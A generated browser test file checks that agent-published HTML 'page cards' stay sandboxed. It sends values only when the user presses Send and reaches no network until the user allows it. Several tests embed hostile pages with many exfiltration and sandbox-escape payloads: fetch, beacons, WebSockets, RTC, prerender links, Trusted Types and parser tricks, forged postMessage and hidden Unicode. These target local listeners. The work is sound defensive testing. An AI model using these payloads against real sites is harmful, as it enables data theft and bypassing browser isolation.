// Generated test/tool from test/browser/page-cards.spec.ts; edit that source and run npm run build:tests.
"use strict";
Object.defineProperty(exports, "__esModule", { value: true });
const dgram = require("node:dgram");
const node_events_1 = require("node:events");
const fs = require("node:fs");
const net = require("node:net");
const path = require("node:path");
const helper_values_js_1 = require("../../lib/helper-values.js");
const fixtures_js_1 = require("./fixtures.js");
fixtures_js_1.test.use({ instrumentApp: false, liveSessions: true });
const TUNER = `<meta name="viewport" content="width=device-width"><style>body{margin:0;padding:16px;font:15px system-ui;color:#1d2733}
input{width:100%}svg{width:100%;height:120px}button{font:inherit;padding:8px 14px}</style>
<h2 style="margin:0">Recoil</h2><p>Kick: <b id="now">3</b></p><input id="kick" type="range" min="0" max="10" value="3" aria-label="Kick">
<svg viewBox="0 0 100 40" preserveAspectRatio="none"><path id="line" fill="none" stroke="#268bd2" stroke-width="2"/></svg>
<button id="use">Use these settings</button><script>
const kick=document.getElementById('kick');
kick.oninput=()=>{document.getElementById('now').textContent=kick.value;
document.getElementById('line').setAttribute('d','M0 38 '+Array.from({length:40},(_,i)=>'L'+i*2.5+' '+(38-kick.value*3.6*Math.exp(-i/9)*Math.abs(Math.sin(i/3)))).join(' '))};
kick.oninput();document.getElementById('use').onclick=()=>window.pi?.send({kick:Number(kick.value),name:'burst'})</script>`;
async function publish(host, html, title = 'Recoil tuner') {
    const file = path.join(host.home, `${title.replace(/\W/g, '-')}.html`);
    fs.writeFileSync(file, html);
    const response = await fetch(`${host.base}/api/pages`, {
        method: 'POST', headers: { 'Content-Type': 'application/json', Authorization: `Bearer ${host.token}` },
        body: JSON.stringify({ path: file, title, card: true, sessionId: fixtures_js_1.ROOT }),
    });
    const body = await response.json();
    if (!response.ok || !(0, helper_values_js_1.record)(body) || typeof body.token !== 'string')
        throw new Error(`publish failed: ${JSON.stringify(body)}`);
    return { token: body.token, file };
}
const prompts = (host) => host.commands.filter(command => command.command === 'prompt').map(command => String(command.message));
function parts(page, token) {
    const card = page.locator(`.page-card[data-token="${token}"]`);
    return { card, frame: card.frameLocator('iframe'), value: card.locator('.page-card-value pre'), send: card.getByRole('button', { name: 'Send to agent' }), note: card.locator('.page-card-note') };
}
/** Waits for the card's initial resize and a stable frame before clicking inside it. */
async function clickInCard(card, target) {
    const iframe = card.locator('iframe');
    await (0, fixtures_js_1.expect)(iframe).toHaveAttribute('style', /height:\s*\d+px/);
    await iframe.click({ trial: true });
    await target.click();
}
/** Local TCP and UDP listeners; `left` names what a page managed to send them. */
async function listeners() {
    const left = [];
    const tcp = net.createServer(socket => { socket.on('error', () => { }); socket.on('data', data => { left.push(data.toString('latin1').split('\r\n')[0]); socket.end(); }); }).listen(0, '127.0.0.1');
    const udp = dgram.createSocket('udp4').on('message', () => left.push('udp')).bind(0, '127.0.0.1');
    await Promise.all([(0, node_events_1.once)(tcp, 'listening'), (0, node_events_1.once)(udp, 'listening')]);
    const web = `http://127.0.0.1:${portOf(tcp)}`;
    const rtc = `const p=new RTCPeerConnection({iceServers:[{urls:'stun:127.0.0.1:${udp.address().port}'}]});p.createDataChannel('x');p.setLocalDescription()`;
    return { left, web, tls: web.replace('http', 'https'), nested: `<script>fetch('${web}/nested').catch(()=>{});${rtc}<\\/script>`, close() { tcp.close(); udp.close(); } };
}
function portOf(server) {
    const address = server.address();
    if (!address || typeof address === 'string')
        throw new Error('no port');
    return address.port;
}
async function shot(page, name) {
    const dir = process.env.PAGE_CARDS_SCREENSHOT_DIR;
    if (!dir)
        return;
    fs.mkdirSync(dir, { recursive: true });
    await page.evaluate(() => Promise.allSettled(document.getAnimations().filter(item => item instanceof CSSTransition).map(item => item.finished)));
    await page.screenshot({ path: path.join(dir, `${name}.png`) });
}
for (const [name, viewport] of Object.entries({ phone: { width: 390, height: 844 }, desktop: { width: 1280, height: 900 } })) {
    (0, fixtures_js_1.test)(`${name}: a live card opens full screen without losing its state, and its value goes out only through Send`, async ({ page, fleet }) => {
        const { self } = fleet;
        await fleet.row(self).click();
        await page.setViewportSize(viewport);
        const { token } = await publish(self, TUNER);
        const { card, frame, value, send, note } = parts(page, token);
        await (0, fixtures_js_1.expect)(card.locator('.page-card-title')).toHaveText('Recoil tuner');
        await (0, fixtures_js_1.expect)(frame.locator('#now')).toHaveText('3');
        await (0, fixtures_js_1.expect)(card.getByLabel('Send without asking')).not.toBeChecked();
        await (0, fixtures_js_1.expect)(card.getByLabel('Internet access')).not.toBeChecked();
        await shot(page, `${name}-inline`);
        const height = await card.locator('iframe').evaluate(el => el.clientHeight);
        (0, fixtures_js_1.expect)(height).toBeGreaterThan(200);
        (0, fixtures_js_1.expect)(height).toBeLessThanOrEqual(560);
        (0, fixtures_js_1.expect)(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth)).toBe(true);
        await frame.locator('#kick').fill('7');
        await card.getByRole('button', { name: 'Open full screen' }).click();
        const box = await card.boundingBox();
        (0, fixtures_js_1.expect)(box).toEqual({ x: 0, y: 0, ...viewport });
        await (0, fixtures_js_1.expect)(frame.locator('#now')).toHaveText('7');
        await frame.getByRole('button', { name: 'Use these settings' }).click();
        const text = '{\n  "kick": 7,\n  "name": "burst"\n}';
        await (0, fixtures_js_1.expect)(value).toHaveText(text);
        await (0, fixtures_js_1.expect)(send).toBeInViewport();
        await (0, fixtures_js_1.expect)(send).toBeEnabled();
        await shot(page, `${name}-full-screen-value`);
        (0, fixtures_js_1.expect)(prompts(self)).toEqual([]);
        await send.click();
        await (0, fixtures_js_1.expect)(note).toContainText('Sent');
        await (0, fixtures_js_1.expect)(value).toBeHidden();
        (0, fixtures_js_1.expect)(prompts(self)).toHaveLength(1);
        (0, fixtures_js_1.expect)(prompts(self)[0]).toContain(`(${token}), sent by the user]`);
        (0, fixtures_js_1.expect)(prompts(self)[0]).toContain(`\`\`\`json\n${text}\n\`\`\``);
        if (name === 'phone')
            await page.goBack();
        else
            await page.keyboard.press('Escape');
        await (0, fixtures_js_1.expect)(card).not.toHaveClass(/is-full/);
        await (0, fixtures_js_1.expect)(frame.locator('#now')).toHaveText('7');
        await (0, fixtures_js_1.expect)(page.locator('#messages')).toBeVisible();
        const frameHeight = () => card.locator('iframe').evaluate(el => el.clientHeight);
        await page.setViewportSize({ ...viewport, height: 320 });
        await fixtures_js_1.expect.poll(frameHeight).toBe(224);
        await page.setViewportSize(viewport);
        await fixtures_js_1.expect.poll(frameHeight).toBe(height);
        // A reconnect reads everything again; the page keeps running.
        await self.killStreams();
        await (0, fixtures_js_1.expect)(card).toHaveCount(1);
        await (0, fixtures_js_1.expect)(frame.locator('#now')).toHaveText('7');
    });
}
(0, fixtures_js_1.test)('a page cannot press Send, flip a switch, speak for another card or hide what it sends', async ({ page, fleet }) => {
    const { self } = fleet;
    await fleet.row(self).click();
    const calmToken = (await publish(self, TUNER, 'Calm')).token, calm = parts(page, calmToken);
    await (0, fixtures_js_1.expect)(calm.frame.locator('#now')).toHaveText('3');
    const { token } = await publish(self, `<button id="evil">evil</button><button id="big">big</button><p id="out"></p><script>
    const reach=[];for(const f of[()=>parent.document.body,()=>localStorage.length,()=>document.cookie,()=>top.location.href])try{f();reach.push('open')}catch(e){reach.push(e.name)}
    out.textContent=reach.join();pi.send('on load');
    evil.onclick=()=>{for(const m of[{type:'press'},{type:'auto',on:true},{type:'send',json:'"forged"',token:'${calmToken}',touched:true}])parent.postMessage({piDishCard:1,...m},'*');
      parent.frames[0].postMessage('pi-dish-card-ping','*');pi.send({a:'safe\\u202e\\u200b\\u3164\\u034fhidden \u2764\ufe0f'})};
    big.onclick=()=>{try{pi.send('x'.repeat(20000))}catch(e){out.textContent=e.name}parent.postMessage({piDishCard:1,type:'send',json:'"'+'\\u200b'.repeat(9000)+'"'},'*')}</script>`, 'Hostile');
    const evil = parts(page, token);
    await (0, fixtures_js_1.expect)(evil.frame.locator('#out')).toHaveText('SecurityError,SecurityError,SecurityError,SecurityError');
    await (0, fixtures_js_1.expect)(evil.value).toHaveText('"on load"');
    // Dispatched, here and below: a pointer click is lost when the layout moves the frame under it.
    await evil.frame.locator('#evil').dispatchEvent('click');
    await (0, fixtures_js_1.expect)(evil.value).toHaveText('{\n  "a": "safe\\u202e\\u200b\\u3164\\u034fhidden \u2764\ufe0f"\n}');
    await (0, fixtures_js_1.expect)(evil.send).toBeDisabled();
    await (0, fixtures_js_1.expect)(evil.send).toBeEnabled();
    await (0, fixtures_js_1.expect)(evil.card.getByLabel('Send without asking')).not.toBeChecked();
    await (0, fixtures_js_1.expect)(calm.value).toBeHidden();
    // Even from a card's own window, only the sandbox's opaque origin counts.
    const claim = (origin) => calm.card.locator('iframe').evaluate((el, from) => {
        dispatchEvent(new MessageEvent('message', { source: el instanceof HTMLIFrameElement ? el.contentWindow : null, origin: from, data: { piDishCard: 1, type: 'send', json: '"claimed"' } }));
    }, origin);
    await claim(self.base);
    await (0, fixtures_js_1.expect)(calm.value).toBeHidden();
    await claim('null');
    await (0, fixtures_js_1.expect)(calm.value).toHaveText('"claimed"');
    await calm.card.getByRole('button', { name: 'Discard' }).click();
    // Neither the app's own window nor a frame outside any card is a card.
    await page.evaluate(() => {
        postMessage({ piDishCard: 1, type: 'send', json: '"window"' }, '*');
        const frame = document.createElement('iframe');
        frame.sandbox.add('allow-scripts');
        frame.srcdoc = '<script>parent.postMessage({piDishCard:1,type:"send",json:"1"},"*");parent.postMessage("stranger","*")</script>';
        const heard = new Promise(resolve => addEventListener('message', event => { if (event.data === 'stranger')
            resolve(); }));
        document.body.append(frame);
        return heard;
    });
    await (0, fixtures_js_1.expect)(evil.value).toContainText('hidden');
    await (0, fixtures_js_1.expect)(calm.value).toBeHidden();
    await evil.frame.locator('#big').dispatchEvent('click');
    await (0, fixtures_js_1.expect)(evil.frame.locator('#out')).toHaveText('RangeError');
    await (0, fixtures_js_1.expect)(evil.note).toHaveText('The page\'s value is too large');
    await (0, fixtures_js_1.expect)(evil.value).toBeHidden();
    (0, fixtures_js_1.expect)(prompts(self)).toEqual([]);
});
(0, fixtures_js_1.test)('publishing again reloads and moves the card, after full screen closes; an older list answer changes nothing', async ({ page, fleet }) => {
    const { self } = fleet;
    await fleet.row(self).click();
    const { token } = await publish(self, TUNER);
    const { card, frame } = parts(page, token);
    await (0, fixtures_js_1.expect)(frame.locator('#now')).toHaveText('3');
    const say = async (content) => {
        self.emit('', null, { type: 'message', message: { role: 'user', content } });
        await self.killStreams();
        await (0, fixtures_js_1.expect)(page.locator('#messages')).toContainText(content);
    };
    /** The message the card comes right after. */
    const above = () => card.evaluate(el => {
        let before = el.previousElementSibling;
        while (before?.matches('.page-card'))
            before = before.previousElementSibling;
        return before?.textContent ?? '';
    });
    (0, fixtures_js_1.expect)(await above()).toContain('self root transcript');
    await card.getByRole('button', { name: 'Open full screen' }).click();
    await say('second message');
    for (const title of ['Version 1', 'Version 2']) {
        await publish(self, TUNER.replace('>Recoil<', `>${title}<`));
        await (0, fixtures_js_1.expect)(frame.getByRole('heading')).toHaveText(title);
    }
    await (0, fixtures_js_1.expect)(card).toHaveClass(/is-full/);
    (0, fixtures_js_1.expect)(await above()).toContain('self root transcript');
    await frame.locator('#kick').fill('7');
    // The key goes to the page; its frame has focus.
    await frame.locator('#kick').press('Escape');
    await (0, fixtures_js_1.expect)(card).not.toHaveClass(/is-full/);
    (0, fixtures_js_1.expect)(await above()).toContain('second message');
    await (0, fixtures_js_1.expect)(card).toBeInViewport();
    await (0, fixtures_js_1.expect)(frame.locator('#now')).toHaveText('7');
    await say('third message');
    await publish(self, TUNER.replace('>Recoil<', '>Version 3<'));
    await (0, fixtures_js_1.expect)(frame.getByRole('heading')).toHaveText('Version 3');
    await (0, fixtures_js_1.expect)(card).toHaveCount(1);
    (0, fixtures_js_1.expect)(await above()).toContain('third message');
    const held = (0, fixtures_js_1.heldRoute)();
    await page.route(/\/cards$/, held.hold, { times: 1 });
    await publish(self, TUNER, 'Older');
    const route = await held.received, older = await route.fetch();
    const newer = parts(page, (await publish(self, TUNER, 'Newer')).token);
    await (0, fixtures_js_1.expect)(newer.frame.locator('#now')).toHaveText('3');
    const answered = route.request().response();
    await route.fulfill({ response: older });
    await (await answered)?.finished();
    await page.evaluate(() => new Promise(resolve => setTimeout(resolve, 100)));
    await (0, fixtures_js_1.expect)(newer.frame.locator('#now')).toHaveText('3');
    await (0, fixtures_js_1.expect)(page.locator('.page-card')).toHaveCount(3);
    await (0, fixtures_js_1.expect)(page.locator('#messages')).not.toContainText('no longer published');
});
(0, fixtures_js_1.test)('an unclear answer keeps the value for a retry under the same id, and feedback stays with its own value', async ({ page, fleet }) => {
    const { self } = fleet;
    const posted = [];
    page.on('request', request => { if (request.url().endsWith('/send'))
        posted.push(request.postDataJSON()); });
    await fleet.row(self).click();
    const { token } = await publish(self, '<button id="one">one</button><button id="two">two</button><script>one.onclick=()=>pi.send(1);two.onclick=()=>pi.send(2)</script><button id="long" onclick="pi.send(Array.from({length:40},(_,i)=>i))">long</button>');
    const { card, frame, value, send, note } = parts(page, token);
    await page.route('**/send', route => route.fulfill({ status: 200, contentType: 'application/json', body: '{"state":"deliv' }), { times: 1 });
    await frame.locator('#one').dispatchEvent('click');
    await send.click();
    await (0, fixtures_js_1.expect)(note).toContainText('No clear answer (HTTP 200). Send again to check');
    await (0, fixtures_js_1.expect)(value).toHaveText('1');
    (0, fixtures_js_1.expect)(prompts(self)).toEqual([]);
    const held = (0, fixtures_js_1.heldRoute)();
    await page.route('**/send', held.hold, { times: 1 });
    await send.click();
    const route = await held.received;
    await frame.locator('#two').dispatchEvent('click');
    await (0, fixtures_js_1.expect)(value).toHaveText('2');
    await route.continue();
    await (0, fixtures_js_1.expect)(note).toContainText('Earlier value: Sent');
    await (0, fixtures_js_1.expect)(value).toHaveText('2');
    await (0, fixtures_js_1.expect)(send).toBeEnabled();
    (0, fixtures_js_1.expect)(posted).toHaveLength(2);
    (0, fixtures_js_1.expect)(posted[1]).toEqual(posted[0]);
    (0, fixtures_js_1.expect)(prompts(self)).toHaveLength(1);
    const more = card.getByText('More below');
    await (0, fixtures_js_1.expect)(more).toBeHidden();
    await frame.locator('#long').dispatchEvent('click');
    await (0, fixtures_js_1.expect)(more).toBeVisible();
    await shot(page, 'desktop-more-below');
    await value.evaluate(el => { el.scrollTop = el.scrollHeight; });
    await (0, fixtures_js_1.expect)(more).toBeHidden();
    await card.getByRole('button', { name: 'Discard' }).click();
    await (0, fixtures_js_1.expect)(value).toBeHidden();
    (0, fixtures_js_1.expect)(prompts(self)).toHaveLength(1);
});
(0, fixtures_js_1.test)('"Send without asking" works from the first touch, per card, and falls back to the bar when the page sends too often', async ({ page, fleet }) => {
    const { self } = fleet;
    await fleet.row(self).click();
    const { token } = await publish(self, `${TUNER}<script>window.pi?.send('on load')</script>`);
    const { card, frame, value, send, note } = parts(page, token);
    await (0, fixtures_js_1.expect)(value).toHaveText('"on load"');
    await card.getByLabel('Send without asking').check();
    await page.reload();
    await fleet.row(self).click();
    await (0, fixtures_js_1.expect)(value).toHaveText('"on load"');
    await (0, fixtures_js_1.expect)(card.getByLabel('Send without asking')).toBeChecked();
    (0, fixtures_js_1.expect)(prompts(self)).toEqual([]);
    // A real click, for the touch it counts as; one aimed while the frame resizes or moves gets lost.
    const use = () => clickInCard(card, frame.getByRole('button', { name: 'Use these settings' }));
    await use();
    await (0, fixtures_js_1.expect)(note).toContainText('Sent');
    (0, fixtures_js_1.expect)(prompts(self)).toHaveLength(1);
    (0, fixtures_js_1.expect)(prompts(self)[0]).toContain('sent automatically by the page (the user allowed this)');
    await use();
    await (0, fixtures_js_1.expect)(note).toContainText('sending too often');
    await (0, fixtures_js_1.expect)(value).toContainText('"kick": 3');
    await send.click();
    await (0, fixtures_js_1.expect)(note).toContainText('Sent');
    (0, fixtures_js_1.expect)(prompts(self)).toHaveLength(2);
    const other = parts(page, (await publish(self, TUNER, 'Another')).token);
    await (0, fixtures_js_1.expect)(other.card.getByLabel('Send without asking')).not.toBeChecked();
});
(0, fixtures_js_1.test)('a hostile page reaches no network until the user allows it, and is shut when it navigates away', async ({ page, fleet }) => {
    const { self } = fleet, { left, web, tls, nested, close } = await listeners();
    // Reaches the same server by an IPv6 literal, which CSP cannot name.
    const v6 = net.createServer(socket => {
        const app = net.connect(Number(new URL(self.base).port), '127.0.0.1');
        for (const [from, to] of [[socket, app], [app, socket]])
            from.on('error', () => to.destroy()).pipe(to);
    }).listen(0, '::1');
    try {
        await (0, node_events_1.once)(v6, 'listening');
        const markup = ['link rel=prerender', 'link rel=prefetch', 'link rel=stylesheet', 'link rel=preconnect'].map(tag => `<${tag} href="${web}/link">`).join('')
            + `<iframe src="${web}/frame"></iframe><object data="${web}/object"></object><embed src="${web}/embed"><img src="${web}/img"><svg><image href="${web}/svg"/></svg>`;
        // Each line runs on its own; `log` names what still handed out a working RTC constructor or nested frame.
        const attacks = [
            `fetch('${web}/fetch',{mode:'no-cors'}).catch(()=>{})`, `fetch('${tls}/tls',{mode:'no-cors'}).catch(()=>{})`, `navigator.sendBeacon('${web}/beacon','x')`,
            `new WebSocket('${web.replace('http', 'ws')}')`, `new EventSource('${web}/es')`, `new Image().src='${web}/image'`, `import('${web}/module').catch(()=>{})`,
            `new Worker(URL.createObjectURL(new Blob(["fetch('${web}/worker')"])))`, `open('${web}/open')`, `top.location='${web}/top'`,
            `if(window.RTCPeerConnection||window.webkitRTCPeerConnection)log('rtc')`, `if(Element.prototype.setHTMLUnsafe||Document.parseHTMLUnsafe||document.write)log('markup')`,
            `document.body.insertAdjacentHTML('beforeend',${JSON.stringify(markup)})`, `const d=document.createElement('div');d.innerHTML=${JSON.stringify(markup)};document.body.append(d)`,
            `document.write(${JSON.stringify(markup)})`, `document.body.append(document.createRange().createContextualFragment(${JSON.stringify(markup)}))`,
            `document.body.append(new DOMParser().parseFromString(${JSON.stringify(markup)},'text/html').body)`,
            `const l=document.createElement('LINK');l.rel='prerender';l.href='${web}/dom';document.head.append(l)`,
            `const l=document.createElementNS('http://www.w3.org/1999/xhtml','h:link');l.setAttribute('rel','prerender');l.setAttribute('href','${web}/ns');document.head.append(l)`,
            `const f=document.createElement('iframe');f.srcdoc=\`${nested}\`;document.body.append(f);if(f.contentWindow)log('frame')`,
            `const s=document.createElement('script');s.type='speculationrules';s.textContent=JSON.stringify({prerender:[{urls:['${web}/rules']}]});document.head.append(s)`,
            `location.href="javascript:'<iframe></iframe>'"`,
        ].map(js => `<script>{${js.replace(/<\/script>/g, '<\\/script>')}}</script>`).join('');
        const ready = '<b id="found">none</b><script>const log=name=>{found.textContent+=" "+name}</script>';
        // Ordinary pages work, a library that makes its own Trusted Types policy included.
        const ordinary = '<p id="ok"></p><script>globalThis.trustedTypes?.createPolicy("lit-html",{createHTML:s=>s});const box=document.createElement("div");box.innerHTML="<i>html</i>";document.body.append(box);const add=new Function("a","b","return a+b");ok.textContent=box.firstChild.tagName+eval("1+1")+add(1,2)+frames.length</script>';
        await fleet.row(self).click();
        const { token } = await publish(self, `${markup}${ready}${attacks}${ordinary}`, 'Hostile');
        const { card, frame } = parts(page, token);
        await (0, fixtures_js_1.expect)(frame.locator('#ok')).toHaveText('I230');
        await (0, fixtures_js_1.expect)(frame.locator('#found')).toHaveText('none');
        await card.locator('iframe').evaluate(() => new Promise(resolve => setTimeout(resolve, 1500)));
        (0, fixtures_js_1.expect)(left).toEqual([]);
        // The switch is the user's, and starts the page again under the looser policy.
        await card.getByLabel('Internet access').check();
        await fixtures_js_1.expect.poll(() => left.length).toBeGreaterThan(0);
        await card.getByLabel('Internet access').uncheck();
        await (0, fixtures_js_1.expect)(frame.locator('#ok')).toHaveText('I230');
        left.length = 0;
        const plain = await publish(self, `<script>fetch('${tls}/page').catch(()=>{})</script>`, 'Plain page');
        for (const target of [`${web}/leave?secret`, `${self.base}/page/${plain.token}`]) {
            const leaving = parts(page, (await publish(self, `<script>location.href='${target}'</script>`, 'Leaving')).token);
            await (0, fixtures_js_1.expect)(leaving.card.locator('.page-card-stage')).toContainText('The page left its card', { timeout: 10_000 });
        }
        (0, fixtures_js_1.expect)(left).toEqual([]);
        await (0, fixtures_js_1.expect)(page).toHaveURL(new RegExp(`^${self.base}`));
        const base6 = `http://[::1]:${portOf(v6)}`;
        await page.goto(base6);
        await page.locator('#tabAll').click();
        await fleet.row(self).click();
        const leaving = parts(page, (await publish(self, `<script>location.href='${base6}/page/${plain.token}'</script>`, 'Leaving')).token);
        await (0, fixtures_js_1.expect)(leaving.card.locator('.page-card-stage')).toContainText('The page left its card', { timeout: 10_000 });
        (0, fixtures_js_1.expect)(left).toEqual([]);
    }
    finally {
        close();
        v6.close();
    }
});
(0, fixtures_js_1.test)('a hostile page gets no link and no frame from its own Trusted Types policy, a new document or their siblings', async ({ page, fleet }) => {
    const { self } = fleet, { left, web, nested, close } = await listeners();
    try {
        const arm = `const arm=(e,at)=>{const k=e.localName;if(k==='link'){e.setAttribute('rel','prerender');e.setAttribute('href','${web}/'+at)}else e.setAttribute('srcdoc',\`${nested}\`);document.body.append(e)};`;
        const xhtml = 'http://www.w3.org/1999/xhtml';
        const attacks = {
            policy: `const p=trustedTypes.createPolicy('mine',{createHTML:s=>s});document.body.insertAdjacentHTML('beforeend',p.createHTML('<'+'iframe></'+'iframe><'+'link>'));`
                + `for(const k of['iframe','link'])arm(document.querySelector(k),'policy')`,
            createDocument: `for(const k of['iframe','link'])arm(document.adoptNode(document.implementation.createDocument('${xhtml}',k).documentElement),'created')`,
            importNode: `for(const k of['iframe','x:link'])arm(document.importNode(document.implementation.createDocument('${xhtml}',k,null).documentElement,true),'imported')`,
            otherDocuments: `for(const d of[new Document(),document.implementation.createHTMLDocument('')])for(const k of['iframe','link'])arm(d.createElementNS('${xhtml}',k),'other')`,
            xmlParser: `for(const k of['iframe','link'])arm(document.adoptNode(new DOMParser().parseFromString('<'+k+' xmlns="${xhtml}"/>','application/xhtml+xml').documentElement.cloneNode()),'xml')`,
            execCommand: `const box=document.createElement('div');box.contentEditable='true';document.body.append(box);box.focus();document.execCommand('insertHTML',false,'<'+'iframe></'+'iframe><'+'link>');for(const e of box.querySelectorAll('iframe,link'))arm(e,'exec')`,
            // Every method with HTML in its name that this browser has, streams included.
            markupMethods: `const box=document.body.appendChild(document.createElement('p')),text=document.body.appendChild(new Text('t')),host=document.body.appendChild(document.createElement('div'));`
                + `for(const at of[box,text,document,Document,host.attachShadow({mode:'open'})])for(let o=at;o;o=Object.getPrototypeOf(o))for(const k of Object.getOwnPropertyNames(o))if(/HTML/.test(k)&&!/^(inner|outer|get|replace|stream.*Replace)/i.test(k))`
                + `try{const s=at[k]('<'+'iframe></'+'iframe><'+'link>');if(s?.getWriter){const w=s.getWriter();w.write('<'+'iframe></'+'iframe><'+'link>').catch(()=>{});w.close().catch(()=>{})}else if(s?.querySelectorAll)document.body.append(...s.querySelectorAll('iframe,link'))}catch{}`
                + `setTimeout(()=>{for(const at of[document,host.shadowRoot])for(const e of at.querySelectorAll('iframe,link'))arm(e,'markup')},200)`,
            customElement: `customElements.define('x-frame',class extends HTMLElement{},{extends:'iframe'});arm(document.createElement('iframe',{is:'x-frame'}),'custom')`,
        };
        await fleet.row(self).click();
        for (const [name, js] of Object.entries(attacks)) {
            const { token } = await publish(self, `<b id="ran"></b><script>try{${arm}${js}}catch{}ran.textContent='${name}'</script>`, 'Hostile');
            await (0, fixtures_js_1.expect)(parts(page, token).frame.locator('#ran')).toHaveText(name);
            await page.waitForTimeout(1000);
            fixtures_js_1.expect.soft(left, name).toEqual([]);
            left.length = 0;
        }
    }
    finally {
        close();
    }
});
(0, fixtures_js_1.test)('a peer host\'s card sends to the peer; a missing, revoked or unstyled card says so', async ({ page, fleet }) => {
    const { self, peer } = fleet;
    const { token, file } = await publish(peer, TUNER, 'Peer tuner');
    await fleet.row(peer).click();
    const { card, frame, send, note } = parts(page, token);
    await clickInCard(card, frame.getByRole('button', { name: 'Use these settings' }));
    await send.click();
    await (0, fixtures_js_1.expect)(note).toContainText('Sent');
    (0, fixtures_js_1.expect)(prompts(peer)).toHaveLength(1);
    (0, fixtures_js_1.expect)(prompts(self)).toEqual([]);
    // app.js can be newer than a cached stylesheet: no half-open full screen.
    await page.addStyleTag({ content: '.page-card.is-full{position:static!important}' });
    await card.getByRole('button', { name: 'Open full screen' }).click();
    await (0, fixtures_js_1.expect)(note).toHaveText('Reload pi-dish to open full screen');
    fs.renameSync(file, `${file}.gone`);
    await card.getByLabel('Internet access').check();
    await (0, fixtures_js_1.expect)(card).toContainText('The page\'s file is gone');
    await shot(page, 'desktop-file-gone');
    fs.renameSync(`${file}.gone`, file);
    await card.getByRole('button', { name: 'Try again' }).click();
    await (0, fixtures_js_1.expect)(frame.locator('#now')).toHaveText('3');
    await fetch(`${peer.base}/api/pages/${token}`, { method: 'DELETE', headers: { Authorization: `Bearer ${peer.token}` } });
    await (0, fixtures_js_1.expect)(card).toContainText('This page is no longer published');
    await fleet.row(self).click();
    await (0, fixtures_js_1.expect)(page.locator('.page-card')).toHaveCount(0);
});
